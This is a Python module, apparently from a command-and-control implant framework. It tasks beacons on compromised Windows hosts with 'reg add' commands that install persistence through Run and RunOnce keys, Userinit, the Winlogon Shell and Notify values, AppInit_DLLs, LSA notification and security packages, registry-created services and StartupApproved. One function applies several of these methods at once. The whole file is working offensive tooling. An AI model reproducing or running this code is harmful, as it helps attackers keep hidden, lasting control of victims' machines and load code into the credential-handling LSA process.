"""
Registry Persistence — Windows registry-based persistence mechanisms
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class RegistryPersistence:
    """
    Registry persistence module
    
    Methods:
    - Run keys (HKCU, HKLM)
    - RunOnce keys
    - Services
    - Winlogon
    - Explorer shell
    - LSA
    - StartupApproved
    - Userinit
    - AppInit_DLLs
    - WOW64
    """
    
    # Registry paths for persistence
    RUN_HKCU = "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    RUN_HKLM = "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"
    RUNONCE_HKCU = "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"
    RUNONCE_HKLM = "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce"
    USERINIT = "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Userinit"
    SHELL = "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon\\Shell"
    WINLOGON = "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon"
    LSA = "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Control\\Lsa"
    APPINIT_DLLS = "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs"
    WOW64 = "HKEY_LOCAL_MACHINE\\Software\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs_WOW64"
    STARTUP_APPROVED = "HKEY_CURRENT_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run"
    SERVICES = "HKEY_LOCAL_MACHINE\\System\\CurrentControlSet\\Services"
    
    @staticmethod
    def add_run(implant_id: str, name: str, path: str, hklm: bool = True) -> Optional[int]:
        """
        Add to Run registry key
        
        Args:
            implant_id: Beacon ID
            name: Value name
            path: Executable path
            hklm: Use HKLM instead of HKCU
            
        Returns:
            Task ID or None
        """
        key = RegistryPersistence.RUN_HKLM if hklm else RegistryPersistence.RUN_HKCU
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /v "{name}" /t REG_SZ /d "{path}" /f'
        )
    
    @staticmethod
    def add_runonce(implant_id: str, name: str, path: str, hklm: bool = True) -> Optional[int]:
        """
        Add to RunOnce registry key
        
        Args:
            implant_id: Beacon ID
            name: Value name
            path: Executable path
            hklm: Use HKLM instead of HKCU
            
        Returns:
            Task ID or None
        """
        key = RegistryPersistence.RUNONCE_HKLM if hklm else RegistryPersistence.RUNONCE_HKCU
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /v "{name}" /t REG_SZ /d "{path}" /f'
        )
    
    @staticmethod
    def add_userinit(implant_id: str, path: str) -> Optional[int]:
        """
        Add to Userinit registry key
        
        Args:
            implant_id: Beacon ID
            path: Executable path (appended to existing)
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "{RegistryPersistence.USERINIT}" /t REG_SZ /d "{path}," /f'
        )
    
    @staticmethod
    def add_shell(implant_id: str, path: str) -> Optional[int]:
        """
        Replace Shell registry key
        
        Args:
            implant_id: Beacon ID
            path: Executable path
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "{RegistryPersistence.SHELL}" /t REG_SZ /d "{path}" /f'
        )
    
    @staticmethod
    def add_winlogon_notify(implant_id: str, name: str, dll_path: str) -> Optional[int]:
        """
        Add Winlogon Notify DLL
        
        Args:
            implant_id: Beacon ID
            name: Notify name
            dll_path: DLL path
            
        Returns:
            Task ID or None
        """
        key = f"{RegistryPersistence.WINLOGON}\\Notify\\{name}"
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /v "DllName" /t REG_SZ /d "{dll_path}" /f'
        )
    
    @staticmethod
    def add_appinit_dlls(implant_id: str, dll_path: str, wow64: bool = False) -> Optional[int]:
        """
        Add AppInit_DLLs
        
        Args:
            implant_id: Beacon ID
            dll_path: DLL path
            wow64: Use WOW64 key
            
        Returns:
            Task ID or None
        """
        key = RegistryPersistence.WOW64 if wow64 else RegistryPersistence.APPINIT_DLLS
        return manager.add_task(
            implant_id,
            f'reg add "{key}" /t REG_SZ /d "{dll_path}" /f'
        )
    
    @staticmethod
    def add_lsa_notification_packages(implant_id: str, package_name: str) -> Optional[int]:
        """
        Add LSA Notification Package
        
        Args:
            implant_id: Beacon ID
            package_name: Package name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "{RegistryPersistence.LSA}" /v "Notification Packages" /t REG_MULTI_SZ /d "{package_name}" /f'
        )
    
    @staticmethod
    def add_lsa_security_packages(implant_id: str, package_name: str) -> Optional[int]:
        """
        Add LSA Security Package
        
        Args:
            implant_id: Beacon ID
            package_name: Package name
            
        Returns:
            Task ID or None
        """
        return manager.add_task(
            implant_id,
            f'reg add "{RegistryPersistence.LSA}" /v "Security Packages" /t REG_MULTI_SZ /d "{package_name}" /f'
        )
    
    @staticmethod
    def add_service(implant_id: str, name: str, display_name: str, path: str,
                    start_type: str = "auto") -> Optional[int]:
        """
        Create a service via registry
        
        Args:
            implant_id: Beacon ID
            name: Service name
            display_name: Display name
            path: Executable path
            start_type: Start type (auto, manual, disabled)
            
        Returns:
            Task ID or None
        """
        key = f"{RegistryPersistence.SERVICES}\\{name}"
        tasks = []
        
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /f'
        ))
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /v "DisplayName" /t REG_SZ /d "{display_name}" /f'
        ))
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /v "ImagePath" /t REG_EXPAND_SZ /d "{path}" /f'
        ))
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /v "Start" /t REG_DWORD /d "2" /f'  # 2 = auto
        ))
        tasks.append(manager.add_task(
            implant_id,
            f'reg add "{key}" /v "Type" /t REG_DWORD /d "16" /f'  # 16 = win32 service
        ))
        
        return tasks[0] if tasks else None
    
    @staticmethod
    def add_startup_approved(implant_id: str, name: str) -> Optional[int]:
        """
        Add to StartupApproved (Windows 10/11)
        
        Args:
            implant_id: Beacon ID
            name: Executable name
            
        Returns:
            Task ID or None
        """
        # Binary data: 0x02 0x00 0x00 0x00 + 4 zeros
        binary_data = "0200000000000000"
        return manager.add_task(
            implant_id,
            f'reg add "{RegistryPersistence.STARTUP_APPROVED}" /v "{name}" /t REG_BINARY /d "{binary_data}" /f'
        )
    
    @staticmethod
    def remove_run(implant_id: str, name: str, hklm: bool = True) -> Optional[int]:
        """
        Remove from Run registry key
        
        Args:
            implant_id: Beacon ID
            name: Value name
            hklm: Use HKLM instead of HKCU
            
        Returns:
            Task ID or None
        """
        key = RegistryPersistence.RUN_HKLM if hklm else RegistryPersistence.RUN_HKCU
        return manager.add_task(
            implant_id,
            f'reg delete "{key}" /v "{name}" /f'
        )
    
    @staticmethod
    def remove_runonce(implant_id: str, name: str, hklm: bool = True) -> Optional[int]:
        """
        Remove from RunOnce registry key
        
        Args:
            implant_id: Beacon ID
            name: Value name
            hklm: Use HKLM instead of HKCU
            
        Returns:
            Task ID or None
        """
        key = RegistryPersistence.RUNONCE_HKLM if hklm else RegistryPersistence.RUNONCE_HKCU
        return manager.add_task(
            implant_id,
            f'reg delete "{key}" /v "{name}" /f'
        )
    
    @staticmethod
    def check_run(implant_id: str, name: str, hklm: bool = True) -> Optional[int]:
        """
        Check if Run key exists
        
        Args:
            implant_id: Beacon ID
            name: Value name
            hklm: Use HKLM instead of HKCU
            
        Returns:
            Task ID or None
        """
        key = RegistryPersistence.RUN_HKLM if hklm else RegistryPersistence.RUN_HKCU
        return manager.add_task(
            implant_id,
            f'reg query "{key}" /v "{name}"'
        )
    
    @staticmethod
    def add_all_persistence(implant_id: str, name: str, path: str) -> Dict[str, Optional[int]]:
        """
        Add all registry persistence methods
        
        Args:
            implant_id: Beacon ID
            name: Name
            path: Executable path
            
        Returns:
            Dictionary of task IDs
        """
        results = {}
        results["run_hkcu"] = RegistryPersistence.add_run(implant_id, name, path, hklm=False)
        results["run_hklm"] = RegistryPersistence.add_run(implant_id, name, path, hklm=True)
        results["runonce_hkcu"] = RegistryPersistence.add_runonce(implant_id, name, path, hklm=False)
        results["runonce_hklm"] = RegistryPersistence.add_runonce(implant_id, name, path, hklm=True)
        results["userinit"] = RegistryPersistence.add_userinit(implant_id, path)
        results["startup_approved"] = RegistryPersistence.add_startup_approved(implant_id, name)
        return results
